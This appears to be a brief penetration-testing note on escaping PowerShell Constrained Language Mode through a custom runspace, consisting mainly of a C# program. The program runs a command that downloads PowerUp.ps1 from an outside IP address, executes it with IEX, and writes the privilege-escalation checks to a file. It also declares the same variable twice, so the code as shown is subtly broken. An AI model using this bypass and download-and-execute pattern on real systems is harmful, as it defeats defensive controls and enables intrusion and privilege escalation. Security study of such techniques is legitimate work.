# Custom Runspaces

* PowerShell.exe is a GUI application handling input and output
* The real functionality lies inside the _**System.Management.Automation.dll**_ managed DLL

```csharp
using System;
using System.Collections.Generic;
using System.Linq;
using System.Text;
using System.Threading.Tasks;
using System.Management.Automation;
using System.Management.Automation.Runspaces;

namespace PSCLMBypass
{
    internal class Program
    {   
        static void Main(string[] args)
        {   
            Runspace rs = RunspaceFactory.CreateRunspace();
            rs.Open();
            PowerShell ps = PowerShell.Create();
            ps.Runspace = rs; 
    
            // Bypass CLM PoC code
            String cmd = "$ExecutionContext.SessionState.LanguageMode | Out-File -FilePath C:\\Users\\vuln\\test.txt";
            // Bypass CLM to execute PowerUp
            String cmd = "(New-Object System.Net.WebClient).DownloadString('http://192.168.0.74/PowerUp.ps1') | IEX; Invoke-AllChecks | Out-File -FilePath C:\\Users\\vuln\\test.txt";
            ps.AddScript(cmd);
            ps.Invoke();
            rs.Close();
        }   
    }   
}

```
